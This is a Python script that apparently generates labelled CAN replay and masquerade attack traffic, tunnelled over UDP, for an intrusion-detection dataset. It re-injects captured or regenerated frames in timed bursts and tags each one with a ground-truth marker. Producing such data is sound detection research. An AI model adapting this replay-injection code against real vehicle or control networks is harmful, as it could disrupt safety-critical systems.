#!/usr/bin/env python3
"""CAN replay (C_R), masquerading, CAN traffic tunnelled over UDP.
Re-injects legitimate CAN-over-UDP frames unchanged (legitimate ID, payload and MAC). The content
is fully legitimate; the anomaly is purely temporal (duplicates, period). Ground truth is only the
flipped reserved byte and the C_R tag. Without --pcap, the configured periodic messages are
regenerated and replayed (equivalent; this is what run_collection.sh does).

Usage: sudo python3 attacks/can_replay.py --level 2 --seconds 30 [--pcap normal.pcap]
"""
import _boot, argparse, time, itertools
import config as C, common as m

def _load_canudp(pcap):
    """CAN-UDP frames of a benign capture (tag removed, payload kept)."""
    out = []
    for ts, fr in m.pcap_read(pcap):
        if fr[12:14] == b"\x08\x00" and len(fr) > 42 and fr[23] == 17:
            body = fr[14 + 20:]                      # UDP
            if body[8:12] == C.CANUDP_MAGIC:         # UDP payload magic
                out.append(fr[:-C.TAG_LEN])          # drop the original tag (C_R is attached below)
    return out

def _retag(frame_no_tag, resv_flip=True):
    """Flip the reserved byte of a CAN-UDP frame and attach the C_R tag."""
    fr = bytearray(frame_no_tag)
    fr[-1] = fr[-1] | 0x80                           # reserved byte (not used by the model)
    return bytes(fr) + m._tag(C.TAG["C_R"])

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--level", type=int, default=2, choices=[1, 2, 3, 4])
    ap.add_argument("--seconds", type=float, default=30)
    ap.add_argument("--pcap", default=None, help="benign capture to replay (default: regenerate)")
    ap.add_argument("--iface", default=C.IFACE)
    a = ap.parse_args()
    cfg = C.LEVELS["C_R"][a.level]; burst_ms, period_ms = cfg["burst_ms"], cfg["period_ms"]
    tx = m.Sender(a.iface)

    if a.pcap:
        pool = [_retag(f) for f in _load_canudp(a.pcap)]
        if not pool: raise SystemExit("no CAN-UDP frames found in the pcap")
    else:
        seq = itertools.count()
        pool = None   # generate on the fly

    def one():
        if pool is not None:
            # replay captured frames cyclically (identical bytes)
            one.i = getattr(one, "i", 0)
            fr = pool[one.i % len(pool)]; one.i += 1; tx.send(fr)
        else:
            cid, _, data = C.CAN_PERIODIC[getattr(one, "j", 0) % len(C.CAN_PERIODIC)]
            one.j = getattr(one, "j", 0) + 1
            fr = m.canudp_frame(cid, data, next(seq), resv=0x80, tag=C.TAG["C_R"])
            tx.send(fr)

    rate = C.CAN_BASE_RATE_HZ * 4     # replay density (denser than the original -> duplicates)
    end = time.perf_counter() + a.seconds; sent = 0
    try:
        if period_ms == 0:            # continuous (level 4)
            sent += m.pace(rate, a.seconds, one)
        else:
            while time.perf_counter() < end:
                sent += m.pace(rate, burst_ms / 1000.0, one)   # burst
                time.sleep(max(0, (period_ms - burst_ms) / 1000.0))
    finally:
        tx.close()
    print(f"[C_R] level{a.level} burst={burst_ms}ms/period={period_ms}ms -> {sent} frames")

if __name__ == "__main__":
    main()
